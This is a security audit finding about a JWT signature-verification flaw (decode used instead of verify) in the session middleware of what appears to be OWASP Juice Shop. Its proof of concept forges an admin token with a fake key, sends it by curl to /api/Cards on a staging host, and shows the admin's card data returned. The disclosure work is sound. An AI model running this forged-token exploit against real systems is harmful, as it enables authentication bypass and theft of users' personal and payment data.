# Finding: Improper Verification of JWT Signature in Session Middleware

**Severity:** Critical
**CVSS v3.1:** 9.1 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`)
**CWE:** CWE-347 — Improper Verification of Cryptographic Signature
**Affected endpoint:** Global session middleware (all requests); demonstrated via `GET /api/Cards`
**Affected component (white-box):** `lib/insecurity.ts` → `updateAuthenticatedUsers` (~line 189); compiled `build/lib/insecurity.js` line 211

## Description

The session middleware populates the shared `authenticatedUsers` identity map using
`jwt.decode(token)` instead of `jwt.verify(token, publicKey, ...)`. Because `decode()` only
base64-decodes the token and never checks the cryptographic signature, a JWT **forged and signed
with any arbitrary attacker-chosen key** is trusted and stored as a genuine user identity.

Routes that read this map through `appendUserId()` but are **not** additionally protected by the
`isAuthorized()` express-jwt guard — for example `GET /api/Cards`, `/api/Addresss`,
`/api/BasketItems` — then serve or modify the victim's data under the forged `UserId` with no
valid credentials.

## Proof of Concept

1. Forge a token for the administrator (`id:1`) signed with a **fake** key — no password, no login:

   ```bash
   TOKEN=$(node -e "const jwt=require('jsonwebtoken'); console.log(jwt.sign({data:{id:1,email:'admin@juice-sh.op',role:'admin'}}, 'attacker-fake-key', {algorithm:'HS256'}))")
   ```

2. Send it as an `Authorization: Bearer` header to a route that relies on the poisoned map:

   ```
   GET /api/Cards HTTP/1.1
   Host: staging.juice-shop.example.com
   Authorization: Bearer <forged-token>
   ```

   ```bash
   curl -s https://staging.juice-shop.example.com/api/Cards -H "Authorization: Bearer $TOKEN"
   ```

3. The response returns HTTP 200 with the **Administrator's saved payment cards**:

   ```json
   {"status":"success","data":[
     {"UserId":1,"id":3,"fullName":"Administrator","cardNum":"************4368","expMonth":2,"expYear":2081},
     {"UserId":1,"id":4,"fullName":"Administrator","cardNum":"************8108","expMonth":4,"expYear":2086}]}
   ```

**Core proof (verify vs. decode).** The same forged token is *rejected* by `jwt.verify()` against
the server's public key but *accepted* by the vulnerable `jwt.decode()`:

```
verify() -> REJECTED (invalid signature)
decode() -> ACCEPTED -> {"id":1,"email":"admin@juice-sh.op","role":"admin"}
```

**Browser reproduction (no terminal).** The identical flaw is reproducible from the browser
console: forge the token with the Web Crypto API, set `localStorage.token` + the `token` cookie,
and the frontend sends it as `Authorization: Bearer`, returning the admin's cards. See
`CWE-347_Reproduction_Steps.md` → *Part 5 — Reproduce in the UI (browser console)* for the exact
console snippets.

> **Note on transport.** The token must be supplied in the `Authorization: Bearer` header.
> `appendUserId` (`lib/insecurity.ts:178`) looks up the identity map with
> `tokenMap[utils.jwtFrom(req)]`, and `jwtFrom` (`lib/utils.ts:163`) only parses the
> `Authorization` header — not the cookie. Supplying the token only as a cookie yields
> `Cannot read properties of undefined (reading 'data')`.

## Impact

An attacker can forge a trusted identity without any password or login:

- **Identity spoofing / authentication bypass** — self-signed tokens are accepted as real users.
- **Horizontal account takeover** — read and modify another user's saved cards, addresses, and
  basket items on routes gated only by `appendUserId()`.
- **Sensitive data exposure** — access victim PII and payment-card metadata under a forged identity.
- **Data integrity loss** — create or alter records (cards, addresses, basket items) attributed to
  the victim's `UserId`.

**Scope note (precision).** Routes carrying the separate `isAuthorized()` express-jwt guard, and
`/rest/user/whoami` (which calls `verify()`), correctly reject the forged token. The flaw is
exploitable specifically on routes that trust the poisoned map without an additional signature
check — e.g. `/api/Cards` is registered with `appendUserId()` but no `isAuthorized()`
(`server.ts:471`).
